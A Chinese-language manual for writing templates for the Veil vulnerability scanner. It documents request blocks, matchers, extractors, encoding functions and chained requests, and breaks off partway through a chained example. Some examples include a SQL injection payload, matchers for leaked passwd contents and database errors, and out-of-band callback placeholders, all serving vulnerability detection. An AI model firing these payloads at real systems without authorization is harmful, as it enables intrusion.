# Veil POC 编写完全手册

> 适用版本：Veil v1.0 | 文件扩展名：`.poc` | 编码：UTF-8

---

## 目录

1. [文件整体结构](#1-文件整体结构)
2. [行前缀速查表](#2-行前缀速查表)
3. [元数据（`## `）](#3-元数据--)
4. [变量定义（`#$ `）](#4-变量定义-)
5. [HTTP 请求块](#5-http-请求块)
   - 5.1 [请求行](#51-请求行)
   - 5.2 [请求头](#52-请求头)
   - 5.3 [请求体 Body](#53-请求体-body)
   - 5.4 [请求级指令（`#@ `）](#54-请求级指令-)
6. [匹配器（Matcher）完整参考](#6-匹配器matcher完整参考)
   - 6.1 [左值（LHS）完整列表](#61-左值lhs完整列表)
   - 6.2 [运算符完整列表](#62-运算符完整列表)
   - 6.3 [逻辑运算符与优先级](#63-逻辑运算符与优先级)
   - 6.4 [每个运算符详解](#64-每个运算符详解)
   - 6.5 [多条 Matcher 与 condition](#65-多条-matcher-与-condition)
7. [提取器（Extractor）完整参考](#7-提取器extractor完整参考)
   - 7.1 [提取来源（from）完整列表](#71-提取来源from完整列表)
   - 7.2 [提取方法完整列表](#72-提取方法完整列表)
   - 7.3 [提取器参数完整列表](#73-提取器参数完整列表)
   - 7.4 [各方法详解](#74-各方法详解)
8. [占位符与模板引擎](#8-占位符与模板引擎)
   - 8.1 [内置变量完整列表](#81-内置变量完整列表)
   - 8.2 [内置函数完整列表](#82-内置函数完整列表)
   - 8.3 [每个函数详解](#83-每个函数详解)
   - 8.4 [嵌套与迭代解析规则](#84-嵌套与迭代解析规则)
9. [多请求链式 POC（`---`）](#9-多请求链式-poc--)
10. [注释规则](#10-注释规则)
11. [解析器行为与边界规则](#11-解析器行为与边界规则)
12. [完整综合示例](#12-完整综合示例)
13. [常见错误与正确写法对照表](#13-常见错误与正确写法对照表)

---

## 1. 文件整体结构
```
  ## 元数据行（可选，建议写在最前面）              
  #$ 变量定义行（可选）                            
                                                  
  METHOD /path HTTP/1.1               ← HTTP 请求行（必须）  
  Header-Name: value                  ← 请求头（可选）       
                                      ← 空行（分隔头与体）   
  请求体内容                           ← Body（可选）         
                                                  
  #@ directive: value                 ← 请求级指令           
  #> extract: name=X,...              ← 提取器              
                                                  
  ---                                 ← 多请求分隔符         
                                                  
  METHOD /path2 HTTP/1.1              ← 第二个请求块         
  ...   
```
**解析规则：**

- 文件内容按 `---`（独占一行，允许前后有空白字符）分割为多个 **请求块（block）**
- 每个块内部按顺序经历四个状态：`Pre → Headers → Body → Directives`
- 状态一旦进入 Directives 就不会回退，Body 和 Headers 已关闭
- 全局的 `##` 和 `#$` 在任何状态下都可以出现，效果等同于写在文件顶部

---

## 2. 行前缀速查表

| 前缀    | 必须有空格 | 作用                         | 可出现的位置     |
|---------|-----------|------------------------------|-----------------|
| `## `   | ✅ 必须   | 元数据字段                    | 任意位置        |
| `#$ `   | ✅ 必须   | 变量定义                      | 任意位置        |
| `#@ `   | ✅ 必须   | 请求指令 / 匹配器              | 请求头区或指令区 |
| `#> `   | ✅ 必须   | 提取器                        | 请求头区或指令区 |
| `# `    | —         | 普通注释，整行被忽略           | 任意位置        |
| `#`     | —         | 空注释行，整行被忽略           | 任意位置        |
| `---`   | —         | 多请求块分隔符（独占一行）     | 块与块之间      |

> ⚠️ **前缀后面必须有一个空格。**  
> `##name:` 会被解析器**静默忽略**（不报错，也不处理）。  
> `#@matcher:` 同理。  
> `@ condition: and`（漏掉 `#`）同样被**静默忽略**。

---

## 3. 元数据（`## `）

格式：`## 字段名: 值`

元数据描述这个 POC 的身份信息，同时可用于命令行 `-severity`、`-tags`、`-cve` 参数过滤模板。

### 所有支持的元数据字段

| 字段名        | 类型       | 说明                                               | 是否必填 |
|-------------|------------|--------------------------------------------------|--------|
| `name`      | 字符串     | 模板显示名称；缺失时结果中显示文件路径              | 推荐填写 |
| `author`    | 字符串     | 模板作者                                           | 否      |
| `severity`  | 枚举       | 严重级别，见下方枚举值                             | 否（默认 `info`） |
| `cve`       | 字符串     | CVE 编号，建议格式 `CVE-YYYY-NNNNN`               | 否      |
| `tags`      | 逗号列表   | 标签，多个用英文逗号分隔，可用 `-tags` 过滤        | 否      |
| `description` | 字符串   | 漏洞描述，仅供阅读，不影响扫描逻辑                 | 否      |
| `reference` | 字符串     | 参考链接；可以写多行，每行一个 `## reference: URL` | 否      |
| `references`| 字符串     | 同 `reference`，两者完全等效                       | 否      |
| `任意字段名`| 字符串     | 虽然大部分为否但建议都写头部信息 比如 affects、cvss-score、fofa-query、verification                       | 否      |

### `severity` 的合法枚举值（严格小写）

| 值         | 含义     | 终端颜色 |
|----------|----------|--------|
| `critical` | 严重     | 红色    |
| `high`     | 高危     | 黄色    |
| `medium`   | 中危     | 蓝色    |
| `low`      | 低危     | 青色    |
| `info`     | 信息     | 绿色    |

> 解析器对 severity 执行 `strings.ToLower(val)`，所以写 `High` 也能被解析，但推荐统一小写。

### 示例

```poc
## name: Jakarta Tomcat 3.1 and 3.0 - Information Disclosure
## author: hack007x
## severity: medium
## cve: CVE-2000-0760
## tags: cve,cve2000,jakarta,tomcat,exposure
## description: Jakarta Tomcat 3.1 and 3.0 under Apache contain a vulnerability in the Snoop servlet that reveals sensitive system information when a remote attacker requests a nonexistent URL with a .snp extension.
## affects: Apache Tomcat 3.0, 3.1
## reference: https://www.exploit-db.com/exploits/20132
## reference: https://nvd.nist.gov/vuln/detail/CVE-2000-0760
## cvss-score: 6.4
## shodan-query: cpe:"cpe:2.3:a:apache:tomcat"
## fofa-query: body="apache tomcat" | body="jk status manager"
## verification: true
```

---

## 4. 变量定义（`#$ `）

格式：`#$ 变量名 = 值` 或 `#$ 变量名 = "值"` 或 `#$ 变量名 = '值'`

- 变量名必须是合法标识符：以字母或下划线开头，后跟字母、数字、下划线（`[A-Za-z_][A-Za-z0-9_]*`）
- 值可以用双引号 `"..."` 或单引号 `'...'` 包裹，也可以不加引号
- 值中可以包含 `{{其他变量}}` 占位符（会在实际执行时解析，不是在定义时解析）
- 可在请求路径、请求头、请求体、匹配器中通过 `{{变量名}}` 引用
- 变量名**区分大小写**（查找时先精确匹配，再进行大小写不敏感的回退匹配）
- 定义在 `#$` 中的变量**优先级低于**提取器提取到的同名变量

### 示例

```poc
#$ path = /api/v1/users
#$ payload = "admin' OR '1'='1"
#$ token = Bearer_test123
#$ marker = {{random_str(12)}}
```

引用：

```poc
GET {{path}}?id={{payload}} HTTP/1.1
Authorization: {{token}}
```

---

## 5. HTTP 请求块

### 5.1 请求行

格式：`METHOD /path` 或 `METHOD /path HTTP/1.1`（HTTP 版本号可省略）

**HTTP 方法必须大写**。支持的全部方法：

| 方法        | 说明                   |
|-----------|----------------------|
| `GET`     | 获取资源               |
| `POST`    | 提交数据               |
| `PUT`     | 更新资源               |
| `DELETE`  | 删除资源               |
| `PATCH`   | 部分更新               |
| `HEAD`    | 只获取响应头            |
| `OPTIONS` | 查询服务器支持的方法     |
| `TRACE`   | 回显请求（调试）        |
| `CONNECT` | 建立隧道               |

**路径规则：**

- 支持相对路径（`/admin/users`）：会自动拼接到目标 URL 的 `scheme://host` 后面
- 支持绝对 URL（`https://other.com/api`）：直接使用，忽略目标 URL
- 路径中可使用任意 `{{变量}}` 占位符

```poc
GET /actuator/env HTTP/1.1

POST /api/login HTTP/1.1

DELETE https://{{Hostname}}/api/user/1 HTTP/1.1
```

---

### 5.2 请求头

紧跟请求行之后，格式为 `Header-Name: 值`，每行一个。

- Header 名和值都支持 `{{变量}}` 占位符
- 遇到**空行**时，解析器从 Headers 状态转入 Body 状态
- 遇到 `#@ ` 或 `#> ` 时，直接转入 Directives 状态（跳过 Body）

```poc
GET /admin HTTP/1.1
Host: {{Hostname}}
User-Agent: {{random_ua}}
Accept: application/json, text/html
Content-Type: application/x-www-form-urlencoded
Authorization: Bearer {{token}}
X-Forwarded-For: 127.0.0.1
X-Custom-Header: {{base64(admin:password)}}
Cookie: session={{session_id}}
```

---

### 5.3 请求体 Body

请求头与 Body 之间必须有**一个空行**。Body 内容直到遇到第一个 `#@ ` 或 `#> ` 行为止。

- Body 支持任意文本，包括 JSON、XML、表单数据、二进制文本等
- Body 中支持 `{{变量}}` 占位符
- 末尾多余的空行会被 `strings.TrimSpace` 自动去掉

```poc
POST /api/login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"username":"{{user}}","password":"{{pass}}","remember":true}

#@ matcher: status_code == 200
```

```poc
POST /upload HTTP/1.1
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

username=admin&password={{url_encode(p@ss!word)}}&action=login
```

---

### 5.4 请求级指令（`#@ `）

每个 `#@ ` 行指定一条指令，作用于**当前请求块**。

#### 全部支持的指令键（key）

| 指令键              | 值类型        | 默认值   | 说明                                               |
|-------------------|-------------|---------|--------------------------------------------------|
| `matcher`         | 表达式字符串  | 无      | 添加一条匹配规则（详见第 6 节）                    |
| `condition`       | `and` / `or` | `and`   | 控制多条 matcher 之间的逻辑关系                   |
| `follow_redirects`| 布尔值       | `true`  | 是否跟随 HTTP 重定向                              |
| `timeout`         | 整数（秒）   | `10`    | 本请求的超时时间，覆盖全局 `-timeout`             |
| `oob`             | `dns`/`http` | 无      | 声明期望的 OOB 带外回调类型                       |

#### `follow_redirects` 的合法值

`true` / `false` / `1` / `0` / `yes`（均被解析为布尔值）

> 注意：只有 `true`、`1`、`yes` 这三个值会被解析为 **true**，其余任何值（包括 `false`、`0`、`no` 乃至拼写错误）都被解析为 **false**。

#### `timeout` 的合法值

任意正整数，单位为秒。若值不能被 `strconv.Atoi` 解析为整数，则**静默保持默认值 10**，不报错。

#### `oob` 的合法值

| 值      | 说明                         |
|--------|------------------------------|
| `dns`  | 期望触发 DNS 查询回调         |
| `http` | 期望触发 HTTP 请求回调        |

#### 示例

```poc
GET /slow-api HTTP/1.1
Host: {{Hostname}}

#@ timeout: 30
#@ follow_redirects: false
#@ condition: or
#@ matcher: status_code == 200
#@ matcher: status_code == 302
#@ oob: dns
#@ matcher: oob_received == true
```

---

## 6. 匹配器（Matcher）完整参考

匹配器格式：`#@ matcher: 表达式`

匹配器用于判断 HTTP 响应是否符合漏洞特征。**只有所有请求块的所有匹配器全部通过，才最终判定为漏洞存在。**

---

### 6.1 左值（LHS）完整列表

左值代表从 HTTP 响应中取出哪一部分进行比较。

| 左值写法                          | 说明                                                     | 数据类型 |
|----------------------------------|--------------------------------------------------------|--------|
| `status_code`                    | HTTP 响应状态码，如 `200`、`404`                         | 整数    |
| `status`                         | 同 `status_code`，两者完全等效                           | 整数    |
| `body`                           | 完整的响应体文本                                         | 字符串  |
| `url`                            | 最终响应的 URL（跟随重定向后的实际 URL）                  | 字符串  |
| `oob_received`                   | 是否收到 OOB 带外回调，固定为 `true` 或 `false`           | 布尔值  |
| `header["Header-Name"]`          | 指定响应头的值，Header 名**不区分大小写**                 | 字符串  |
| `header['Header-Name']`          | 同上，支持单引号                                         | 字符串  |
| `headers["Header-Name"]`         | 同上，`header` 和 `headers` 等效                        | 字符串  |
| `headers.header-name`            | 点号语法，Header 名会被转为小写后查找                     | 字符串  |
| `header.header-name`             | 同上                                                     | 字符串  |

> **注意：** 响应头的 Key 在内部统一转为小写后再做比较，因此 `header["Content-Type"]` 和 `header["content-type"]` 等效。

---

### 6.2 运算符完整列表

| 运算符          | 适用类型     | 区分大小写 | 说明                                               |
|---------------|------------|----------|----------------------------------------------------|
| `==`          | 整数/字符串/布尔 | ✅ 是   | 完全相等                                           |
| `!=`          | 整数/字符串/布尔 | ✅ 是   | 不等于                                             |
| `<`           | 整数         | —        | 小于                                               |
| `>`           | 整数         | —        | 大于                                               |
| `<=`          | 整数         | —        | 小于等于                                           |
| `>=`          | 整数         | —        | 大于等于                                           |
| `contains`    | 字符串       | ❌ 否    | 左值包含右值子串（**不区分大小写**）                |
| `not_contains`| 字符串       | ❌ 否    | 左值不包含右值子串（**不区分大小写**）              |
| `matches`     | 字符串       | ❌ 否    | 左值匹配正则表达式（自动加 `(?is)` 标志：忽略大小写+点号匹配换行） |
| `starts_with` | 字符串       | ✅ 是    | 左值以右值开头（**区分大小写**）                   |
| `ends_with`   | 字符串       | ✅ 是    | 左值以右值结尾（**区分大小写**）                   |

> **整数与字符串的自动判断：**  
> 当 LHS 是 `status_code` / `status` 时，LHS 为整数类型；其余 LHS 均为字符串类型。  
> 当 LHS 为整数且 RHS 能被转换为整数时，使用整数比较；否则退化为字符串比较。

---

### 6.3 逻辑运算符与优先级

| 运算符      | 优先级（从高到低） | 说明                             |
|-----------|--------------|--------------------------------|
| `(...)` 括号 | 最高         | 强制提升括号内表达式的优先级      |
| `not ` 前缀 | 高           | 单词形式的 NOT，后跟空格          |
| `!` 前缀   | 高           | 符号形式的 NOT（不能用于 `!=`）   |
| `&&`      | 中           | 与（AND），两边都为 true 才为 true |
| `\|\|`    | 低           | 或（OR），任意一边为 true 就为 true |

**求值顺序：**
1. 先分割 `||`（最低优先级）
2. 再分割 `&&`
3. 最后处理 `not`/`!` 前缀和括号

> 括号、引号内的字符串以及正则 `/pattern/` 内的 `||` / `&&` 不会被当作逻辑运算符分割。

---

### 6.4 每个运算符详解

#### `==`（等于）

- **对整数**：直接数值比较
- **对字符串**：区分大小写的完全匹配
- **对布尔值**（`oob_received`）：与 `true` 或 `false` 比较

```poc
#@ matcher: status_code == 200
#@ matcher: body == "OK"
#@ matcher: oob_received == true
#@ matcher: header["server"] == "nginx"
```

#### `!=`（不等于）

与 `==` 逻辑相反。

```poc
#@ matcher: status_code != 404
#@ matcher: body != ""
#@ matcher: oob_received != false
```

#### `<`、`>`、`<=`、`>=`（数值比较）

**仅用于整数类型**（`status_code` / `status`）。

```poc
#@ matcher: status_code >= 200
#@ matcher: status_code < 300
#@ matcher: status_code >= 200 && status_code <= 299
```

#### `contains`（包含）

- 检查左值字符串**是否包含**右值子串
- **不区分大小写**（源码：`strings.Contains(strings.ToLower(lhs), strings.ToLower(rhs))`）
- 右值必须加引号（单引号或双引号均可）

```poc
#@ matcher: body contains "root:x:0:0"
#@ matcher: body contains "Exception"
#@ matcher: url contains "/admin"
#@ matcher: header["content-type"] contains "application/json"
```

#### `not_contains`（不包含）

- 检查左值字符串**是否不包含**右值子串
- **不区分大小写**

```poc
#@ matcher: body not_contains "Access Denied"
#@ matcher: body not_contains "403 Forbidden"
```

#### `matches`（正则匹配）

- 使用 Go 标准库 `regexp` 进行正则匹配
- 自动在模式前添加 `(?is)` 标志：
  - `i`：**忽略大小写**
  - `s`：**点号 `.` 匹配换行符**
- 正则写法：`/pattern/`（两端加斜杠）或直接写无引号的 pattern
- 两端斜杠仅作为定界符，不是正则的一部分

```poc
#@ matcher: body matches /root:\w+:\d+:\d+/
#@ matcher: body matches /\{"token":"[a-f0-9]{32}"\}/
#@ matcher: body matches /error|exception|warning/
#@ matcher: url matches /\/api\/v[0-9]+\//
```

#### `starts_with`（以…开头）

- 检查左值字符串是否以右值开头
- **区分大小写**
- 右值必须加引号

```poc
#@ matcher: body starts_with "{"
#@ matcher: body starts_with "<?xml"
#@ matcher: url starts_with "https://"
```

#### `ends_with`（以…结尾）

- 检查左值字符串是否以右值结尾
- **区分大小写**
- 右值必须加引号

```poc
#@ matcher: body ends_with "}"
#@ matcher: url ends_with ".php"
```

#### `not`（非，前缀写法）

```poc
#@ matcher: not body contains "permission denied"
#@ matcher: !body contains "login required"
```

> `not ` 和 `!` 完全等效，后面可以跟任意复杂表达式（包括带括号的复合表达式）。

#### 字符串右值的转义序列

当右值用引号包裹时，支持以下转义：

| 写法   | 含义       |
|------|----------|
| `\n` | 换行符     |
| `\t` | Tab 键    |
| `\r` | 回车符     |

```poc
#@ matcher: body contains "line1\nline2"
```

---

### 6.5 多条 Matcher 与 condition

当一个请求块有多条 `#@ matcher:` 时，由 `#@ condition:` 控制它们的组合方式。

| condition 值 | 语义                                              |
|------------|--------------------------------------------------|
| `and`（默认）| 所有 matcher 全部为 true，才认为该请求通过         |
| `or`       | 任意一个 matcher 为 true，就认为该请求通过         |

```poc
# AND 示例：必须同时满足状态码 200 且 body 包含关键词
#@ condition: and
#@ matcher: status_code == 200
#@ matcher: body contains "admin_panel"

# OR 示例：检测多种 SQL 错误关键词，任意一个即可
#@ condition: or
#@ matcher: body contains "SQL syntax"
#@ matcher: body contains "ORA-01756"
#@ matcher: body contains "mysql_fetch"
```

> **注意：** 单条 matcher 内部也可以用 `&&` / `||` 组合复杂逻辑。  
> `#@ condition:` 控制的是**多条 matcher 行之间**的关系。

---

## 7. 提取器（Extractor）完整参考

提取器格式：`#> extract: key=value, key=value, ...`

提取器从 HTTP 响应中抓取一个值，存入指定变量名，供**后续请求块**通过 `{{变量名}}` 引用。

---

### 7.1 提取来源（from）完整列表

| `from` 值                   | 说明                                                 |
|---------------------------|------------------------------------------------------|
| `body`（默认，空时也是 body）| 完整响应体文本                                        |
| `url`                     | 最终响应的 URL                                        |
| `status_code`             | HTTP 状态码（以**字符串**形式返回，如 `"200"`）        |
| `status`                  | 同 `status_code`，完全等效                            |
| `header` / `headers`      | 所有响应头拼接成的字符串，格式为 `key: value\n` 逐行  |
| `header["Header-Name"]`   | 指定响应头的值，Header 名不区分大小写                 |
| `header['Header-Name']`   | 同上，支持单引号                                      |
| `headers["Header-Name"]`  | 同上，`header` 和 `headers` 等效                     |
| `headers.header-name`     | 点号语法，Header 名转为小写后查找                     |

> 如果 `from` 指定的值无法识别，默认退回到 `body`。

---

### 7.2 提取方法完整列表

| 方法关键字 | 参数写法         | 说明                              |
|-----------|----------------|----------------------------------|
| `regex`   | `regex=/pattern/` | 正则表达式提取，自动加 `(?is)` 标志 |
| `json`    | `json=$.path`  | JSON 路径提取                     |
| `kval`    | `kval=key`     | Key=Value 格式提取                |
| `xpath`   | `xpath=//path` | XPath 提取（当前为**空实现**，始终返回空字符串）|

> **方法选择优先级（从源码 switch-case 顺序）：**  
> `regex` > `json` > `xpath` > `kval`  
> 若同时写了多个方法，只有第一个匹配的会生效。

---

### 7.3 提取器参数完整列表

| 参数名       | 是否必填 | 默认值    | 说明                                              |
|------------|--------|---------|--------------------------------------------------|
| `name`     | ✅ 必填  | —       | 变量名，用于后续 `{{变量名}}` 引用；必须是合法标识符 |
| `from`     | 否      | `body`  | 提取来源（见 7.1）                                |
| `regex`    | 见说明  | —       | 正则表达式（三种方法之一）                         |
| `json`     | 见说明  | —       | JSON 路径（三种方法之一）                          |
| `xpath`    | 见说明  | —       | XPath 表达式（空实现）                            |
| `kval`     | 见说明  | —       | Key 名称（三种方法之一）                          |
| `group`    | 否      | `1`     | 正则捕获组编号，`0`=整个匹配，`1`=第一捕获组，以此类推 |
| `internal` | 否      | `false` | 设为 `true` 或 `1` 时，该变量不输出到报告，仅用于链式传递 |

---

### 7.4 各方法详解

#### `regex`（正则提取）

- 正则写在两端斜杠之间：`regex=/pattern/`
- 自动加 `(?is)` 标志（忽略大小写，点号匹配换行）
- `group` 参数控制返回哪个捕获组：
  - `group=0`：返回**整个匹配**
  - `group=1`（默认）：返回**第一个捕获组** `(...)` 的内容
  - `group=2`：第二个捕获组，以此类推
- 若 group 超出实际捕获组数量，返回整个匹配（`m[0]`）

```poc
# 提取 CSRF token（第一捕获组）
#> extract: name=csrf, from=body, regex=/name="csrf_token" value="([^"]+)"/, group=1

# 提取整个匹配（group=0）
#> extract: name=version_line, from=body, regex=/Apache\/[\d.]+/, group=0

# 提取第二捕获组
#> extract: name=user_id, from=body, regex=/("id"\s*:\s*(\d+))/, group=2

# 从响应头中提取
#> extract: name=redirect_url, from=header["location"], regex=/(.+)/, group=1
```

#### `json`（JSON 路径提取）

- 路径格式：`$.field.subfield` 或 `.field.subfield` 或 `field.subfield`（前缀 `$` 和 `.` 会被自动去掉）
- 支持数组下标：用数字作为路径段，如 `$.users.0.name` 表示 `users[0].name`
- 路径不区分大小写（直接使用 JSON key 的原始大小写）
- 若路径不存在，返回空字符串
- 返回值通过 `fmt.Sprintf("%v", value)` 转为字符串

```poc
# 提取嵌套字段
#> extract: name=token, from=body, json=$.data.access_token

# 提取数组第一个元素的字段
#> extract: name=first_user, from=body, json=$.users.0.email

# 省略 $. 前缀
#> extract: name=status, from=body, json=code

# 提取数字
#> extract: name=total, from=body, json=$.pagination.total
```

#### `kval`（Key=Value 提取）

- 提取文本中 `key=value` 或 `key: value` 格式的值
- 使用的正则模式：`` `(?i)KEY\s*[=:]\s*([^\s,;&'"<>]+)` ``
- Key 匹配**不区分大小写**
- 提取内容到第一个空白字符、`,`、`;`、`&`、`'`、`"`、`<`、`>` 为止

```poc
# 从 body 中提取 token=xxx
#> extract: name=session, from=body, kval=PHPSESSID

# 从响应头中提取 server 值
#> extract: name=server_info, from=headers, kval=Server

# 从 body 中提取配置键值
#> extract: name=db_host, from=body, kval=database_host
```

#### `xpath`（XPath 提取，空实现）

> ⚠️ **当前版本 XPath 提取器是空实现，永远返回空字符串。**  
> 若需要使用 XPath，需要在 `extractor.go` 中集成 `antchfx/xpath` 或 `golang.org/x/net/html` 库。

```poc
# 语法合法，但当前版本不会返回任何值
#> extract: name=title, from=body, xpath=//title/text()
```

#### `internal`（内部变量）

将 `internal=true` 或 `internal=1` 标记的变量**不会出现在扫描报告和终端输出中**，但仍然可以在后续请求中引用。适合用于中间步骤（如认证 Token）。

```poc
# 提取 token，标记为内部，不输出到报告
#> extract: name=auth_token, from=body, json=$.token, internal=true

# 提取到的 auth_token 仍然可以在下一个请求中使用
```

---

## 8. 占位符与模板引擎

格式：`{{表达式}}`

占位符可以出现在：请求路径、请求头（键名和值）、请求体。  
**不能**出现在匹配器表达式内部（匹配器对纯文本操作，占位符不做二次解析）。

解析引擎先查函数，再查动态内置变量，再查存储变量（先区分大小写，再不区分大小写），最后保持原样 `{{表达式}}`。

---

### 8.1 内置变量完整列表

以下变量由 Veil 在扫描时根据**目标 URL** 自动生成，无需 `#$` 定义。

| 变量名           | 说明                                                | 举例（目标：`https://example.com:8080/app`）|
|----------------|---------------------------------------------------|------------------------------------------|
| `{{Hostname}}`  | 仅主机名，不含端口                                  | `example.com`                            |
| `{{Host}}`      | 主机名:端口                                         | `example.com:8080`                       |
| `{{BaseURL}}`   | `scheme://host:port`                              | `https://example.com:8080`               |
| `{{RootURL}}`   | 同 `BaseURL`，完全等效                             | `https://example.com:8080`               |
| `{{Scheme}}`    | 协议部分                                           | `https`                                  |
| `{{Port}}`      | 端口号字符串（若 URL 未写端口，https 默认 443，http 默认 80）| `8080`                          |
| `{{Path}}`      | URL 路径部分（若无路径，值为 `/`）                  | `/app`                                   |
| `{{random_ua}}` | 每次调用随机返回以下 5 个 UA 字符串中的一个：Chrome Win/Mac/Linux、Firefox Win/Mac | 见下方 |
| `{{timestamp}}` | 当前 Unix 时间戳（十进制整数字符串）                | `1711900000`                             |
| `{{oob_domain}}`| OOB 回调域名，需通过命令行 `-oob-domain xxx` 指定   | `abc.oast.fun`                           |
| `{{oob_host}}`  | 同 `oob_domain`，完全等效                          | `abc.oast.fun`                           |
| `{{oob_url}}`   | `http://oob_domain`                               | `http://abc.oast.fun`                    |

**`{{random_ua}}` 包含的 UA 字符串（5 个）：**

```
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 ... Chrome/122.0.0.0 Safari/537.36
Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 ... Chrome/122.0.0.0 Safari/537.36
Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 ... Chrome/122.0.0.0 Safari/537.36
Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0
Mozilla/5.0 (Macintosh; Intel Mac OS X 14.3; rv:123.0) Gecko/20100101 Firefox/123.0
```

---

### 8.2 内置函数完整列表

| 函数名             | 参数数量    | 说明                                   |
|------------------|-----------|--------------------------------------|
| `base64`         | 1         | Base64 标准编码（Standard Encoding，含 `=` 填充） |
| `base64_decode`  | 1         | Base64 解码（自动尝试有无 `=` 填充两种格式） |
| `url_encode`     | 1         | URL 编码（`net/url.QueryEscape`，空格变 `+`） |
| `url_decode`     | 1         | URL 解码（`net/url.QueryUnescape`）    |
| `md5`            | 1         | MD5 哈希，返回 32 位小写十六进制字符串  |
| `sha1`           | 1         | SHA-1 哈希，返回 40 位小写十六进制字符串 |
| `sha256`         | 1         | SHA-256 哈希，返回 64 位小写十六进制字符串 |
| `hex_encode`     | 1         | 十六进制编码（每字节变两个十六进制字符） |
| `hex_decode`     | 1         | 十六进制解码（十六进制字符串 → UTF-8）  |
| `to_lower`       | 1         | 字符串转小写                           |
| `to_upper`       | 1         | 字符串转大写                           |
| `trim`           | 1         | 去除字符串首尾的空白字符               |
| `len`            | 1         | 返回字符串**字节长度**（非 Unicode 字符数） |
| `reverse`        | 1         | 按 Unicode 字符（rune）反转字符串      |
| `replace`        | 3         | 将字符串中**所有**出现的 old 替换为 new |
| `concat`         | 1 或更多  | 将所有参数拼接为一个字符串（可变参数）  |
| `random_str`     | 0 或 1    | 随机小写字母字符串；参数为长度（默认 8） |
| `random_int`     | 0 或 2    | 随机整数；参数为 `min, max`（默认 0, 65535），范围 `[min, max)`  |

---

### 8.3 每个函数详解

#### `base64(x)` — Base64 编码

使用 Go 的 `base64.StdEncoding`（含 `=` 填充的标准编码）。

```poc
#$ auth = {{base64(admin:password123)}}
# 结果：YWRtaW46cGFzc3dvcmQxMjM=

GET /protected HTTP/1.1
Authorization: Basic {{base64({{user}}:{{pass}})}}
```

---

#### `base64_decode(x)` — Base64 解码

先尝试标准解码（含填充），失败则尝试 RawStdEncoding（无填充）。

```poc
#$ decoded = {{base64_decode(YWRtaW46cGFzc3dvcmQ=)}}
# 结果：admin:password
```

---

#### `url_encode(x)` — URL 编码

使用 `url.QueryEscape`：空格变 `+`，特殊字符变 `%XX`。

```poc
GET /search?q={{url_encode(hello world & more)}} HTTP/1.1
# 路径变为：/search?q=hello+world+%26+more
```

---

#### `url_decode(x)` — URL 解码

```poc
#$ raw = {{url_decode(hello%20world%3D1)}}
# 结果：hello world=1
```

---

#### `md5(x)` — MD5 哈希

```poc
#$ hash = {{md5(password)}}
# 结果：5f4dcc3b5aa765d61d8327deb882cf99
```

---

#### `sha1(x)` — SHA-1 哈希

```poc
#$ h = {{sha1(password)}}
# 结果：5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8
```

---

#### `sha256(x)` — SHA-256 哈希

```poc
#$ h = {{sha256(password)}}
# 结果：5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
```

---

#### `hex_encode(x)` — 十六进制编码

```poc
#$ hex = {{hex_encode(ABC)}}
# 结果：414243
```

---

#### `hex_decode(x)` — 十六进制解码

```poc
#$ str = {{hex_decode(48656c6c6f)}}
# 结果：Hello
```

---

#### `to_lower(x)` — 转小写

```poc
#$ low = {{to_lower(ADMIN)}}
# 结果：admin
```

---

#### `to_upper(x)` — 转大写

```poc
#$ up = {{to_upper(admin)}}
# 结果：ADMIN
```

---

#### `trim(x)` — 去除首尾空白

去除首尾所有 Unicode 空白字符（空格、Tab、换行等）。

```poc
#$ clean = {{trim(  hello world  )}}
# 结果：hello world
```

---

#### `len(x)` — 字节长度

返回字符串的**字节数**（不是 Unicode 字符数，中文等多字节字符每个字符计多个字节）。

```poc
#$ n = {{len(hello)}}
# 结果：5
```

---

#### `reverse(x)` — 反转字符串

按 **Unicode rune** 反转，正确处理多字节字符。

```poc
#$ rev = {{reverse(hello)}}
# 结果：olleh
```

---

#### `replace(x, old, new)` — 替换所有

替换字符串 `x` 中**所有**出现的 `old` 为 `new`（使用 `strings.ReplaceAll`）。

```poc
#$ result = {{replace(hello world world, world, veil)}}
# 结果：hello veil veil

POST /api HTTP/1.1
Content-Type: application/json

{"cmd":"{{replace({{payload}}, ', \')}}"}
```

---

#### `concat(a, b, ...)` — 字符串拼接

将所有参数直接拼接，无分隔符。至少 1 个参数，最多不限。

```poc
#$ full_url = {{concat({{Scheme}}://, {{Hostname}}, /api/v1)}}
# 结果：https://example.com/api/v1

#$ header_val = {{concat(Bearer , {{token}})}}
```

---

#### `random_str(n)` — 随机小写字母字符串

- 参数 `n`：长度（整数），**可省略**，默认为 `8`
- 字符集：`abcdefghijklmnopqrstuvwxyz`（26 个小写字母）
- 每次调用结果不同

```poc
#$ marker = {{random_str(16)}}
# 示例结果：xkqtmzpwabcdefgh

GET / HTTP/1.1
X-Trace-Id: {{random_str()}}
```

---

#### `random_int(min, max)` — 随机整数

- 参数：`min, max`，两个整数，**可省略**，默认范围 `[0, 65535)`
- 返回范围：`[min, max)`（包含 min，不包含 max）
- 若 `max <= min`，直接返回 `min`

```poc
#$ port = {{random_int(10000, 60000)}}
# 示例结果：43210

X-Random-Port: {{random_int(1024, 65535)}}
```

---

### 8.4 嵌套与迭代解析规则

- 占位符支持**嵌套**：`{{base64({{payload}})}}`
- 解析器对整个字符串最多执行 **8 轮**迭代替换，直到没有新的替换发生为止
- 每轮只替换**最内层**（不含花括号嵌套）的 `{{...}}`，从内向外逐层展开

```poc
#$ payload = SELECT 1
#$ encoded = {{base64({{url_encode({{payload}})}})}}
# 第1轮：url_encode(SELECT 1) → SELECT+1
# 第2轮：base64(SELECT+1) → U0VMRUNUKzE=
# 最终：U0VMRUNUKzE=
```

---

## 9. 多请求链式 POC（`---`）

使用 `---`（独占一行，允许前后有空白字符）分隔多个请求块。

**链式执行规则：**

- 请求块按顺序执行
- 第 N 个请求块的**提取器**提取到的变量，从第 N+1 个请求块起可用
- 每个请求块内的 matcher 都必须通过，才继续执行下一块
- **任意一个**请求块的 matcher 不通过，立即终止，不报告漏洞
- 所有请求块的 matcher 全部通过，才最终判定为漏洞存在

```poc
## name: 两步认证绕过
## severity: high

